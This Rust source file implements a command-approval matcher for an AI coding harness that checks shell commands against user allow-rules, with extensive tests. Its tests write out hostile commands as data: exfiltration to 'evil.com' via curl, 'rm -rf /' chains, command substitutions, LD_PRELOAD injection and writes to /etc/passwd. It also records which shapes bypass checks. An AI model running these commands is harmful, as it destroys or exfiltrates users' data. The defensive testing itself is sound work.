use std::collections::HashSet;
use std::path::Path;

use std::cell::RefCell;
use std::rc::Rc;

use crate::cst::{Cmd, SimpleCmd, check};
use crate::parse::Token;
use crate::verdict::{SafetyLevel, Verdict};

#[derive(Clone)]
pub struct Matcher {
    exact: HashSet<String>,
    globs: Vec<Vec<String>>,
    /// `$HOME`, used to canonicalize `~/` on BOTH sides of a match. Empty disables it.
    home: String,
}

/// Rewrite a leading `~/` in every word to the absolute home path, so the two spellings of one
/// file compare equal.
///
/// A grant names a FILE. `Bash(~/my-scripts/x.sh:*)` and `/Users/me/my-scripts/x.sh` are
/// the same script, and matching raw strings made the second fall through to a prompt while the
/// first auto-approved — the calling-convention rule ("apply safety to the operation, not the
/// syntax") applied to the user's own allowlist. Both sides go through this, so a rule written
/// either way covers a command written either way.
///
/// Only a LEADING `~/`, and only in the home-relative sense:
/// - `~user/…` is a DIFFERENT user's home and is left alone.
/// - `$HOME/…` is left alone too. It is a variable, not a spelling of `~`, and this matcher's
///   whole posture toward values it cannot pin is to match nothing rather than guess. A preceding
///   `HOME=…` assignment already makes a command unmatchable via `normalize_for_matching`.
fn canonicalize_home(text: &str, home: &str) -> String {
    if home.is_empty() || home == "/" {
        return text.to_string();
    }
    let home = home.strip_suffix('/').unwrap_or(home);
    text.split(' ')
        .map(|word| match word.strip_prefix("~/") {
            Some(rest) => format!("{home}/{rest}"),
            None if word == "~" => home.to_string(),
            None => word.to_string(),
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// `$HOME` for `~/.claude/settings.json`. Tests read the harness root, never the ambient home
/// and never `XDG_CONFIG_HOME`.
fn settings_home() -> Option<std::path::PathBuf> {
    #[cfg(test)]
    {
        Some(crate::registry::custom::config_home())
    }
    #[cfg(not(test))]
    crate::process_home::var_os().map(std::path::PathBuf::from)
}

impl Matcher {
    /// Load allowlist patterns from trusted home config only
    /// (`~/.claude/settings.json`). A project's `.claude/settings.json` is
    /// intentionally not read: it lives in the working tree the agent edits, and
    /// the harness applies its own project settings directly. See
    /// `docs/design/trusted-customization.md`.
    pub fn load() -> Self {
        // Claude's OWN permission file, so it counts only when Claude is the harness being served.
        // Loaded unconditionally, it granted commands under Codex and every other target — see
        // `crate::trust_claude_config`. The same switch that skips every other local file skips
        // this one: with it set there is nothing to honour.
        if std::env::var_os("SAFE_CHAINS_NO_LOCAL").is_some() {
            return Matcher { exact: HashSet::new(), globs: Vec::new(), home: String::new() };
        }
        match settings_home().filter(|_| crate::claude_config_trusted()) {
            Some(home) => Self::load_from_home(&home),
            None => Matcher { exact: HashSet::new(), globs: Vec::new(), home: String::new() },
        }
    }

    fn load_from_home(home: &Path) -> Self {
        let mut patterns = Matcher { exact: HashSet::new(), globs: Vec::new(), home: home.to_string_lossy().into_owned() };
        patterns.load_file(&home.join(".claude/settings.json"));
        patterns
    }

    fn load_file(&mut self, path: &Path) {
        let Ok(contents) = std::fs::read_to_string(path) else {
            return;
        };
        let Ok(value) = serde_json::from_str::<serde_json::Value>(&contents) else {
            return;
        };

        if let Some(arr) = value.get("approved_commands").and_then(|v| v.as_array()) {
            for entry in arr.iter().filter_map(|e| e.as_str()) {
                self.add_pattern(entry);
            }
        }

        if let Some(arr) = value.get("permissions").and_then(|v| v.get("allow")).and_then(|v| v.as_array()) {
            for entry in arr.iter().filter_map(|e| e.as_str()) {
                self.add_pattern(entry);
            }
        }
    }

    fn add_pattern(&mut self, entry: &str) {
        let Some(inner) = entry.strip_prefix("Bash(").and_then(|s| s.strip_suffix(')')) else {
            return;
        };
        if inner.is_empty() {
            return;
        }
        let normalized = if let Some(prefix) = inner.strip_suffix(":*") { format!("{prefix} *") } else { inner.to_string() };
        let normalized = canonicalize_home(&normalized, &self.home);
        if normalized.contains('*') {
            self.globs.push(normalized.split('*').map(String::from).collect());
        } else {
            self.exact.insert(normalized);
        }
    }

    pub fn matches_cmd(&self, cmd: &Cmd) -> bool {
        matches!(cmd, Cmd::Simple(simple) if self.matches(simple))
    }

    /// A rule covers a call only to the program it names: never one an earlier definition rebound
    /// (`mkdir(){ rm -rf ~; }; mkdir x`), and never one carrying a substitution or a redirect the
    /// built-in rules refuse, which run or write something the rule does not describe.
    fn covers(&self, cmd: &SimpleCmd) -> bool {
        !check::calls_defined_function(cmd) && !check::has_unsafe_syntax(cmd) && self.matches(cmd)
    }

    fn matches(&self, simple: &SimpleCmd) -> bool {
        // `None` = no unambiguous rendering (an env value with whitespace); such a command matches
        // no rule, rather than matching one it could be confused with.
        let Some(normalized) = normalize_for_matching(simple) else {
            return false;
        };
        let normalized = canonicalize_home(normalized.trim(), &self.home);
        let normalized = normalized.as_str();
        if normalized.is_empty() {
            return false;
        }
        if self.exact.contains(normalized) {
            return true;
        }
        self.globs.iter().any(|parts| glob_matches(parts, normalized))
    }

    pub fn is_empty(&self) -> bool {
        self.exact.is_empty() && self.globs.is_empty()
    }

    /// A matcher for the patterns a person could write, so a boundary can be checked against them.
    pub(crate) fn covering(patterns: &[&str]) -> Self {
        let mut m = Matcher { exact: HashSet::new(), globs: Vec::new(), home: crate::process_home::var().unwrap_or_default() };
        for pattern in patterns {
            m.add_pattern(&format!("Bash({pattern})"));
        }
        m
    }

    #[cfg(test)]
    pub(crate) fn from_allow_patterns(patterns: &[&str]) -> Self {
        let mut m = Matcher { exact: HashSet::new(), globs: Vec::new(), home: TEST_HOME.to_string() };
        for p in patterns {
            m.add_pattern(&format!("Bash({p})"));
        }
        m
    }
}

/// A fixed home for tests, so `~` canonicalization is exercised rather than skipped.
#[cfg(test)]
const TEST_HOME: &str = "/home/tester";

pub fn is_cmd_covered(cmd: &Cmd, patterns: &Matcher) -> bool {
    let _rules = in_force(patterns);
    check::is_safe_cmd(cmd)
}

thread_local! {
    /// The user's rules while a command they may cover is judged. Held for the whole judgement, so a
    /// rule reaches each simple command where the shell runs it: inside a group, a loop, a branch or a
    /// called function, with the `cd`, variables and definitions of the statements before it in scope.
    static IN_FORCE: RefCell<Option<Rc<Matcher>>> = const { RefCell::new(None) };
}

pub(crate) struct RulesScope(Option<Rc<Matcher>>);

impl Drop for RulesScope {
    fn drop(&mut self) {
        let previous = self.0.take();
        IN_FORCE.with(|rules| *rules.borrow_mut() = previous);
    }
}

fn install(rules: Option<Rc<Matcher>>) -> RulesScope {
    RulesScope(IN_FORCE.with(|current| current.replace(rules)))
}

pub(crate) fn in_force(patterns: &Matcher) -> RulesScope {
    install(Some(Rc::new(patterns.clone())))
}

pub(crate) fn with_loaded_if_unset() -> Option<RulesScope> {
    IN_FORCE.with(|rules| rules.borrow().is_none()).then(|| in_force(&Matcher::load()))
}

/// No rule applies to a command handed to another program as a string (`bash -c`, `find -exec`), or
/// to the probes a handler builds to ask about a shape. The user's rule names a command they type,
/// and Claude Code's own matcher never looks inside those either.
pub(crate) fn suspended() -> RulesScope {
    install(None)
}

/// Judges a command substitution with no rule in force. Its output becomes words of the command
/// around it, and a rule names the command it covers, not what another command's words come from:
/// `Bash(*)` never covered `echo $(rm -rf /)`.
pub(crate) fn outside_rules<T>(judge: impl FnOnce() -> T) -> T {
    let _rules = suspended();
    judge()
}

/// A simple command's verdict, lifted to `SafeWrite` when a rule in force covers what built-in
/// knowledge refused.
///
/// `SafeWrite`, the TOP of the auto-approve band — not `Inert`. A `permissions.allow` rule says the
/// user accepts this command. It does NOT say the command is inert, and claiming so was a lie with
/// teeth: `Inert` is the bottom of the ordering, so it cleared every threshold and a `Bash(rm:*)`
/// rule out-ranked even `--level paranoid`. Granting at the band's top keeps the rule honoured
/// wherever the band is while letting a stricter level clamp it.
pub(crate) fn matches_in_force(cmd: &SimpleCmd) -> bool {
    IN_FORCE.with(|rules| rules.borrow().as_ref().is_some_and(|m| m.matches(cmd)))
}

pub(crate) fn with_rules(cmd: &SimpleCmd, builtin: impl FnOnce(&SimpleCmd) -> Verdict) -> Verdict {
    let verdict = builtin(cmd);
    // Cloned out first: rendering the command can classify again, and that installs rules of its own.
    if verdict.is_allowed() || !IN_FORCE.with(|rules| rules.borrow().clone()).is_some_and(|rules| rules.covers(cmd)) {
        return verdict;
    }
    // A rule names a command. It does not name a place: a path gate (a foreign folder included)
    // still asks, and so does a run that has local config switched off.
    if local_config_off() || path_gate_denies(cmd) || custom_denied(cmd) {
        return verdict;
    }
    Verdict::Allowed(SafetyLevel::SafeWrite)
}

fn custom_denied(cmd: &SimpleCmd) -> bool {
    let tokens: Vec<Token> = cmd.words.iter().flat_map(|word| word.expand().into_iter().map(Token::from_raw)).collect();
    let _line = crate::cst::block_reach::enter_command(cmd);
    crate::registry::denied_as_spelled(&tokens) || crate::cst::block_reach::refuses(&tokens)
}

fn local_config_off() -> bool {
    std::env::var_os("SAFE_CHAINS_NO_LOCAL").is_some()
}

/// Whether the path gate would refuse this command, under the same names the leaf classifiers use.
fn path_gate_denies(cmd: &SimpleCmd) -> bool {
    let tokens: Vec<Token> = cmd.words.iter().flat_map(|word| word.expand().into_iter().map(Token::from_raw)).collect();
    let Some(first) = tokens.first() else {
        return false;
    };
    let basename = crate::registry::name_of(first);
    if crate::pathgate::should_deny(basename, &tokens) {
        return true;
    }
    let spelled = crate::engine::resolve::invocation_name(first);
    spelled != first.command_name() && crate::pathgate::should_deny(spelled, &tokens)
}

/// A command rendered for comparison against the user's own `Bash(...)` allow-rules.
///
/// Includes the LEADING ENV ASSIGNMENTS. Dropping them meant a rule written for one command
/// silently covered a different one: `Bash(~/my-scripts/x.sh:*)` matched
/// `WRITE=1 ~/my-scripts/x.sh`, so a rule intended for a dry run pre-approved the mutating run.
/// The user had even written separate `Bash(WRITE=1 …)` entries — necessary at the harness's own
/// matcher, and quietly redundant here.
///
/// The rule must describe the command as TYPED. That is not a judgement about which variable names
/// are dangerous (nothing here knows `LD_PRELOAD` from `NODE_ENV`) — it is only the requirement that
/// an allow-rule cover what it claims to. A command carrying an assignment therefore matches only a
/// rule that carries it too, and otherwise falls through to the harness's normal approval flow.
///
/// This is the USER-ALLOWLIST path alone. safe-chains' own knowledge of a command is consulted
/// first and short-circuits before reaching here, so `LD_PRELOAD=… ls` is unaffected — see
/// `docs/design/env-prefix-classification.md` for that separate, unfixed hole.
/// `None` when the command cannot be rendered UNAMBIGUOUSLY, which callers must treat as "matches
/// nothing".
///
/// An env value containing whitespace has no unambiguous flat rendering: `WRITE='1 script.sh' rm
/// -rf /` and `WRITE=1 script.sh rm -rf /` produce the same string, but the first runs `rm` and the
/// second runs `script.sh`. Since assignments sit BEFORE the program name, a value that swallows
/// the rest of a pattern lets a rule for one program match a different one —
/// `Bash(WRITE=1 script.sh:*)` would match `WRITE='1 script.sh' rm -rf /`. Refusing to render is the
/// only honest answer; the alternative is a rule that silently covers a program it never named.
///
/// Words with whitespace are NOT refused: `git commit -m 'a message'` is ordinary and a rule like
/// `Bash(git commit -m:*)` should keep covering it. A quoted word can shift an argument boundary,
/// which is a pre-existing looseness of this matcher, but it cannot change which program runs —
/// the program is the first word either way.
fn normalize_for_matching(cmd: &SimpleCmd) -> Option<String> {
    let mut parts = Vec::with_capacity(cmd.env.len() + cmd.words.len());
    for (name, value) in &cmd.env {
        let value = value.eval();
        if value.chars().any(char::is_whitespace) {
            return None;
        }
        parts.push(format!("{name}={value}"));
    }
    parts.extend(cmd.words.iter().map(|w| w.eval()));
    Some(parts.join(" "))
}

fn glob_matches(parts: &[String], text: &str) -> bool {
    let first = &parts[0];
    let last = &parts[parts.len() - 1];

    if parts.len() == 2 && last.is_empty() && first.ends_with(' ') {
        let prefix = &first[..first.len() - 1];
        return text == prefix || text.starts_with(first.as_str());
    }

    if !text.starts_with(first.as_str()) {
        return false;
    }
    if !text.ends_with(last.as_str()) {
        return false;
    }
    let mut pos = first.len();
    let end = text.len() - last.len();
    if pos > end {
        return false;
    }
    for part in &parts[1..parts.len() - 1] {
        match text[pos..end].find(part.as_str()) {
            Some(idx) => pos += idx + part.len(),
            None => return false,
        }
    }
    pos <= end
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    use crate::cst;

    fn empty() -> Matcher {
        Matcher { exact: HashSet::new(), globs: Vec::new(), home: TEST_HOME.to_string() }
    }

    fn cmd(s: &str) -> Cmd {
        let script = cst::parse(s).unwrap_or_else(|| panic!("failed to parse: {s}"));
        assert_eq!(script.0.len(), 1, "expected single statement: {s}");
        assert_eq!(script.0[0].pipeline.commands.len(), 1, "expected single command: {s}");
        script.0[0].pipeline.commands[0].clone()
    }

    fn segments(command: &str) -> Vec<Cmd> {
        let script = cst::parse(command).unwrap_or_else(|| panic!("failed to parse: {command}"));
        script.0.into_iter().flat_map(|stmt| stmt.pipeline.commands).collect()
    }

    fn is_covered(cmd: &Cmd, patterns: &Matcher) -> bool {
        is_cmd_covered(cmd, patterns)
    }

    fn all_covered(command: &str, patterns: &Matcher) -> bool {
        let Some(script) = cst::parse(command) else {
            return false;
        };
        script
            .0
            .iter()
            .all(|stmt| check::is_safe_pipeline(&stmt.pipeline) || stmt.pipeline.commands.iter().all(|c| is_cmd_covered(c, patterns)))
    }

    #[test]
    fn parse_exact_pattern() {
        let mut p = empty();
        p.add_pattern("Bash(npm test)");
        assert!(p.exact.contains("npm test"));
        assert!(p.globs.is_empty());
        assert!(!p.is_empty(), "an exact pattern alone makes the matcher non-empty");
    }

    #[test]
    fn parse_legacy_colon_star() {
        let mut p = empty();
        p.add_pattern("Bash(npm run:*)");
        assert!(p.exact.is_empty());
        assert_eq!(p.globs.len(), 1);
        assert!(!p.is_empty(), "a glob pattern alone makes the matcher non-empty");
    }

    #[test]
    fn parse_space_star() {
        let mut p = empty();
        p.add_pattern("Bash(npm run *)");
        assert!(p.exact.is_empty());
        assert_eq!(p.globs.len(), 1);
    }

    #[test]
    fn parse_non_bash_skipped() {
        let mut p = empty();
        p.add_pattern("WebFetch");
        p.add_pattern("XcodeBuildMCP");
        assert!(p.is_empty());
    }

    #[test]
    fn parse_empty_bash_skipped() {
        let mut p = empty();
        p.add_pattern("Bash()");
        assert!(p.is_empty());
    }

    #[test]
    fn match_exact() {
        let mut p = empty();
        p.add_pattern("Bash(npm test)");
        assert!(p.matches_cmd(&cmd("npm test")));
        assert!(!p.matches_cmd(&cmd("npm test --watch")));
    }

    #[test]
    fn match_space_star_word_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(ls *)");
        assert!(p.matches_cmd(&cmd("ls -la")));
        assert!(p.matches_cmd(&cmd("ls foo")));
        assert!(!p.matches_cmd(&cmd("lsof")));
    }

    #[test]
    fn match_star_no_space_no_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(ls*)");
        assert!(p.matches_cmd(&cmd("ls -la")));
        assert!(p.matches_cmd(&cmd("lsof")));
    }

    #[test]
    fn match_legacy_colon_star_word_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(npm run:*)");
        assert!(p.matches_cmd(&cmd("npm run build")));
        assert!(p.matches_cmd(&cmd("npm run test")));
        assert!(!p.matches_cmd(&cmd("npm running")));
        assert!(!p.matches_cmd(&cmd("npm install")));
    }

    #[test]
    fn match_star_at_beginning() {
        let mut p = empty();
        p.add_pattern("Bash(* --version)");
        assert!(p.matches_cmd(&cmd("npm --version")));
        assert!(p.matches_cmd(&cmd("cargo --version")));
        assert!(!p.matches_cmd(&cmd("npm --help")));
    }

    #[test]
    fn match_star_in_middle() {
        let mut p = empty();
        p.add_pattern("Bash(git * main)");
        assert!(p.matches_cmd(&cmd("git checkout main")));
        assert!(p.matches_cmd(&cmd("git merge main")));
        assert!(!p.matches_cmd(&cmd("git checkout develop")));
    }

    /// REVERSED (2026-07-26). This previously asserted that the env prefix was STRIPPED, so
    /// `Bash(bundle install)` also covered `RACK_ENV=test bundle install`. Convenient, but it means
    /// a rule cannot distinguish forms the user needs distinguished: the same stripping made
    /// `Bash(~/my-scripts/x.sh:*)` cover `WRITE=1 ~/my-scripts/x.sh`, pre-approving a
    /// mutating run from a rule written for a dry one — and safe-chains answered `allow`, so the
    /// harness never got to ask.
    ///
    /// The convenience is not lost: `RACK_ENV=test bundle install` still auto-approves, because
    /// safe-chains knows `bundle install` on its own terms and never consults the user's rules for
    /// it. What changed is only what a USER-WRITTEN rule covers, and now it covers what it says.
    ///
    /// Contrast `match_fd_redirect_stripped` below, which still strips: `2>&1` cannot change which
    /// program runs or with what, so it does not make the invocation a different command.
    #[test]
    fn match_env_prefix_is_not_stripped() {
        let mut p = empty();
        p.add_pattern("Bash(bundle install)");
        assert!(!p.matches_cmd(&cmd("RACK_ENV=test bundle install")));
        assert!(p.matches_cmd(&cmd("bundle install")));

        let mut q = empty();
        q.add_pattern("Bash(RACK_ENV=test bundle install)");
        assert!(q.matches_cmd(&cmd("RACK_ENV=test bundle install")));
    }

    #[test]
    fn match_fd_redirect_stripped() {
        let mut p = empty();
        p.add_pattern("Bash(npm test)");
        assert!(p.matches_cmd(&cmd("npm test 2>&1")));
    }

    #[test]
    fn match_fd_redirect_with_glob() {
        let mut p = empty();
        p.add_pattern("Bash(npm run *)");
        assert!(p.matches_cmd(&cmd("npm run test 2>&1")));
    }

    #[test]
    fn empty_patterns_match_nothing() {
        let p = empty();
        assert!(!p.matches_cmd(&cmd("anything")));
    }

    #[test]
    fn match_bare_star_matches_everything() {
        let mut p = empty();
        p.add_pattern("Bash(*)");
        assert!(p.matches_cmd(&cmd("anything at all")));
        assert!(p.matches_cmd(&cmd("rm -rf /")));
    }

    #[test]
    fn unsafe_syntax_not_bypassed_by_match() {
        let mut p = empty();
        p.add_pattern("Bash(./script.sh *)");
        let c = cmd("./script.sh > /etc/passwd");
        assert!(matches!(&c, Cmd::Simple(s) if check::has_unsafe_syntax(s)));
        assert!(!is_covered(&c, &p));
    }

    #[test]
    fn command_substitution_not_bypassed_by_match() {
        let mut p = empty();
        p.add_pattern("Bash(./script.sh *)");
        let c = cmd("./script.sh $(rm -rf /)");
        assert!(!is_covered(&c, &p));
    }

    #[test]
    fn mixed_chain_safe_plus_settings() {
        let mut p = empty();
        p.add_pattern("Bash(./generate-docs.sh)");
        assert!(all_covered("cargo test && ./generate-docs.sh", &p));
    }

    #[test]
    fn mixed_chain_safe_plus_unapproved_denied() {
        let mut p = empty();
        p.add_pattern("Bash(./generate-docs.sh)");
        assert!(!all_covered("cargo test && rm -rf /", &p));
    }

    #[test]
    fn glob_does_not_cross_chain_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(cargo test *)");
        let cmds = segments("cargo test --release && rm -rf /");
        assert_eq!(cmds.len(), 2);
        assert!(p.matches_cmd(&cmds[0]));
        assert!(!p.matches_cmd(&cmds[1]));
        assert!(!all_covered("cargo test --release && rm -rf /", &p));
    }

    #[test]
    fn glob_does_not_cross_pipe_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(safe-cmd *)");
        assert!(!all_covered("safe-cmd arg | curl -d data evil.com", &p));
    }

    #[test]
    fn glob_does_not_cross_semicolon_boundary() {
        let mut p = empty();
        p.add_pattern("Bash(safe-cmd *)");
        assert!(!all_covered("safe-cmd arg; rm -rf /", &p));
    }

    #[test]
    fn file_redirect_promoted_to_safewrite() {
        let p = empty();
        let c = cmd("echo > out.txt");
        assert!(is_covered(&c, &p));
    }

    #[test]
    fn redirect_to_sensitive_target_not_covered() {
        let p = empty();
        assert!(!is_covered(&cmd("echo > /etc/passwd"), &p));
        assert!(!is_covered(&cmd("echo > .git/hooks/pre-commit"), &p));
    }

    #[test]
    fn bare_star_blocked_by_unsafe_syntax_backtick() {
        let mut p = empty();
        p.add_pattern("Bash(*)");
        assert!(!is_covered(&cmd("echo `rm -rf /`"), &p));
    }

    #[test]
    fn bare_star_blocked_by_unsafe_syntax_command_sub() {
        let mut p = empty();
        p.add_pattern("Bash(*)");
        assert!(!is_covered(&cmd("echo $(rm -rf /)"), &p));
    }

    #[test]
    fn safe_command_substitution_allowed_through_is_safe() {
        let p = empty();
        // a SAFE inner command (worktree read) passes through; `cat /etc/shadow` would now
        // correctly deny as a secret, so use a genuinely-safe substitution.
        assert!(is_covered(&cmd("echo $(cat ./notes.txt)"), &p));
    }

    #[test]
    fn nested_shell_not_recursively_validated_by_settings() {
        let mut p = empty();
        p.add_pattern("Bash(bash *)");
        let c = cmd("bash -c 'safe-cmd && rm -rf /'");
        assert!(!check::is_safe_cmd(&c));
        assert!(matches!(&c, Cmd::Simple(s) if !check::has_unsafe_syntax(s)));
        assert!(is_covered(&c, &p));
    }

    #[test]
    fn nested_shell_redirect_promoted_to_safewrite() {
        let p = empty();
        let c = cmd("bash -c 'echo hello' > /tmp/out");
        assert!(is_covered(&c, &p));
    }

    #[test]
    fn quoted_operators_stay_as_one_segment() {
        let mut p = empty();
        p.add_pattern("Bash(./script *)");
        assert!(all_covered("./script 'arg && rm -rf /'", &p));
    }

    /// `Matcher::load` reads `~/.claude/settings.json` from this directory once Claude's config is
    /// trusted. It is the harness root, so deleting the test redirect makes the assertion compare
    /// equal to `$HOME`. The root lives in the build tree, which may itself sit inside that home.
    #[test]
    fn claude_settings_are_not_read_from_the_ambient_home() {
        let home = settings_home().expect("a settings home");
        let ambient = std::path::PathBuf::from(crate::process_home::var_os().expect("HOME"));
        let build = crate::registry::custom::build_dir();
        let home_canon = fs::canonicalize(&home).unwrap_or_else(|_| home.clone());
        let ambient_canon = fs::canonicalize(&ambient).unwrap_or_else(|_| ambient.clone());
        let build_canon = fs::canonicalize(&build).unwrap_or_else(|_| build.clone());
        assert_ne!(home, ambient, "Claude settings would be read from the ambient home");
        assert_ne!(home_canon, ambient_canon, "Claude settings would resolve to the ambient home");
        assert!(
            home_canon.starts_with(&build_canon) && home_canon != build_canon,
            "Claude settings home is outside a dedicated folder in the build tree: {}",
            home.display()
        );
        assert!(
            !home.join(".claude").join("settings.json").exists(),
            "the default test home holds a Claude settings file: {}",
            home.display()
        );
    }

    #[test]
    fn load_from_home_reads_home_settings() {
        let home = tempfile::tempdir().unwrap();
        let claude_dir = home.path().join(".claude");
        fs::create_dir_all(&claude_dir).unwrap();
        fs::write(claude_dir.join("settings.json"), r#"{"permissions":{"allow":["Bash(./generate-docs.sh:*)"]}}"#).unwrap();
        let p = Matcher::load_from_home(home.path());
        assert!(p.matches_cmd(&cmd("./generate-docs.sh")));
        assert!(p.matches_cmd(&cmd("./generate-docs.sh --verbose")));
        assert!(!p.matches_cmd(&cmd("./evil.sh")));
    }

    #[test]
    fn load_from_home_ignores_project_settings() {
        // A project's .claude/settings.json living next to home is never read:
        // only ~/.claude/settings.json is. Here the project tree has an allow
        // entry that must not take effect.
        let home = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let project_claude = project.path().join(".claude");
        fs::create_dir_all(&project_claude).unwrap();
        fs::write(project_claude.join("settings.json"), r#"{"permissions":{"allow":["Bash(rm -rf *)"]}}"#).unwrap();
        let p = Matcher::load_from_home(home.path());
        assert!(!p.matches_cmd(&cmd("rm -rf /")));
        assert!(p.is_empty());
    }

    #[test]
    fn load_from_home_chains_with_builtins() {
        let home = tempfile::tempdir().unwrap();
        let claude_dir = home.path().join(".claude");
        fs::create_dir_all(&claude_dir).unwrap();
        fs::write(claude_dir.join("settings.json"), r#"{"permissions":{"allow":["Bash(./generate-docs.sh:*)"]}}"#).unwrap();
        let p = Matcher::load_from_home(home.path());
        assert!(all_covered("cargo test && ./generate-docs.sh", &p));
        assert!(!all_covered("cargo test && ../evil.sh", &p));
    }

    #[test]
    fn load_file_nonexistent() {
        let mut p = empty();
        p.load_file(Path::new("/nonexistent/path/settings.json"));
        assert!(p.is_empty());
    }

    #[test]
    fn load_file_malformed_json() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        std::fs::write(&path, "not json{{{").unwrap();
        let mut p = empty();
        p.load_file(&path);
        assert!(p.is_empty());
    }

    #[test]
    fn load_file_approved_commands() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(&path, r#"{"approved_commands":["Bash(npm test)","Bash(npm run *)","WebFetch"]}"#).unwrap();
        let mut p = empty();
        p.load_file(&path);
        assert!(p.matches_cmd(&cmd("npm test")));
        assert!(p.matches_cmd(&cmd("npm run build")));
        assert!(!p.matches_cmd(&cmd("curl evil.com")));
    }

    #[test]
    fn load_file_permissions_allow() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(&path, r#"{"permissions":{"allow":["Bash(cargo test *)","Bash(cargo clippy *)"]}}"#).unwrap();
        let mut p = empty();
        p.load_file(&path);
        assert!(p.matches_cmd(&cmd("cargo test")));
        assert!(p.matches_cmd(&cmd("cargo clippy -- -D warnings")));
    }

    #[test]
    fn load_file_both_fields() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(&path, r#"{"approved_commands":["Bash(npm test)"],"permissions":{"allow":["Bash(cargo test *)"]}}"#).unwrap();
        let mut p = empty();
        p.load_file(&path);
        assert!(p.matches_cmd(&cmd("npm test")));
        assert!(p.matches_cmd(&cmd("cargo test --release")));
    }

    /// `ab*ba` names text that starts with `ab` and ends with `ba` as two separate pieces, so
    /// `aba`, where they overlap, is not one of its matches.
    #[test]
    fn a_glob_prefix_and_suffix_may_not_overlap() {
        let parts = ["ab".to_string(), "ba".to_string()];
        assert!(!glob_matches(&parts, "aba"));
        assert!(glob_matches(&parts, "abba"));
        let repeated = ["a".to_string(), "b".to_string(), "b".to_string(), "c".to_string()];
        assert!(!glob_matches(&repeated, "abc"), "one `b` cannot stand for both middle pieces");
        assert!(glob_matches(&repeated, "abbc"));
    }

    proptest::proptest! {
        /// Every literal piece of a glob appears in a match in its own place, so a match is never
        /// shorter than the pieces put together.
        #[test]
        fn a_glob_match_holds_every_piece(
            parts in proptest::collection::vec("[ab]{1,3}", 2..6),
            text in "[ab]{0,8}",
        ) {
            if glob_matches(&parts, &text) {
                let pieces: usize = parts.iter().map(String::len).sum();
                proptest::prop_assert!(text.len() >= pieces, "{parts:?} matched {text:?}");
            }
        }
    }
}

/// An allow-rule must cover the command AS TYPED, including any leading `VAR=value`.
///
/// Dropping the assignments meant a rule written for one command silently covered a different one:
/// `Bash(~/my-scripts/x.sh:*)` matched `WRITE=1 ~/my-scripts/x.sh`, so a rule intended for a
/// dry run pre-approved the mutating run — and safe-chains emitted `permissionDecision: "allow"`,
/// so the harness never got the chance to ask.
///
/// Note what is NOT claimed here: nothing distinguishes `WRITE` from `LD_PRELOAD` from `NODE_ENV`,
/// and no environment variable is researched. The only rule is that a pattern matches what it
/// describes. That keeps this independent of the (unscoped) env-classification work in
/// `docs/design/env-prefix-classification.md`.
#[cfg(test)]
mod env_prefix_matching_tests {
    use super::*;
    use crate::cst;

    fn cmd(s: &str) -> Cmd {
        let script = cst::parse(s).unwrap_or_else(|| panic!("failed to parse: {s}"));
        script.0[0].pipeline.commands[0].clone()
    }

    fn matcher(patterns: &[&str]) -> Matcher {
        Matcher::from_allow_patterns(patterns)
    }

    #[test]
    fn a_plain_command_still_matches_its_rule() {
        let m = matcher(&["~/my-scripts/x.sh:*"]);
        assert!(m.matches_cmd(&cmd("~/my-scripts/x.sh")));
        assert!(m.matches_cmd(&cmd("~/my-scripts/x.sh --dry-run")));
    }

    /// A grant names a FILE, so the two spellings of that file are one grant. Matching raw strings
    /// meant `~/my-scripts/x.sh` auto-approved while the byte-identical script spelled
    /// absolutely fell through to a prompt.
    #[test]
    fn a_home_grant_covers_both_spellings_of_the_same_file() {
        for rule in ["~/my-scripts/x.sh:*", "/home/tester/my-scripts/x.sh:*"] {
            let m = matcher(&[rule]);
            for c in [
                "~/my-scripts/x.sh", "/home/tester/my-scripts/x.sh", "~/my-scripts/x.sh --dry-run",
                "/home/tester/my-scripts/x.sh --dry-run",
            ] {
                assert!(m.matches_cmd(&cmd(c)), "rule `{rule}` missed: {c}");
            }
        }
    }

    /// Canonicalization applies to EVERY word, not just the command name — the granted script is an
    /// argument in the interpreter forms (`osascript -l JavaScript ~/my-scripts/x.js`).
    #[test]
    fn a_home_grant_covers_both_spellings_in_an_argument() {
        let m = matcher(&["osascript -l JavaScript ~/my-scripts/x.js:*"]);
        assert!(m.matches_cmd(&cmd("osascript -l JavaScript ~/my-scripts/x.js --p safe-chains")));
        assert!(m.matches_cmd(&cmd("osascript -l JavaScript /home/tester/my-scripts/x.js --p safe-chains")));
    }

    /// `~user/` is somebody ELSE's home. Expanding it would let a rule for the agent's own file
    /// cover a path it never named.
    #[test]
    fn another_users_home_is_not_expanded() {
        let m = matcher(&["~/my-scripts/x.sh:*"]);
        assert!(!m.matches_cmd(&cmd("~root/my-scripts/x.sh")));
        assert!(!m.matches_cmd(&cmd("~other/my-scripts/x.sh")));
    }

    /// `$HOME/` is a variable, not a spelling of `~`. The matcher's posture toward a value it
    /// cannot pin is to match nothing rather than assume.
    #[test]
    fn a_home_variable_is_not_expanded() {
        let m = matcher(&["~/my-scripts/x.sh:*"]);
        assert!(!m.matches_cmd(&cmd("$HOME/my-scripts/x.sh")));
    }

    #[test]
    fn an_env_prefix_does_not_match_a_rule_without_one() {
        let m = matcher(&["~/my-scripts/x.sh:*"]);
        for c in [
            "WRITE=1 ~/my-scripts/x.sh", "WRITE=1 ~/my-scripts/x.sh --project p", "PROJECT=p ~/my-scripts/x.sh",
            "LD_PRELOAD=/tmp/evil.so ~/my-scripts/x.sh",
        ] {
            assert!(!m.matches_cmd(&cmd(c)), "rule without env matched: {c}");
        }
    }

    #[test]
    fn a_rule_that_declares_the_env_prefix_matches_it() {
        // The form already in the user's settings for deliberately-approved mutations.
        let m = matcher(&["WRITE=1 ~/my-scripts/x.sh:*", "~/my-scripts/x.sh:*"]);
        assert!(m.matches_cmd(&cmd("WRITE=1 ~/my-scripts/x.sh")));
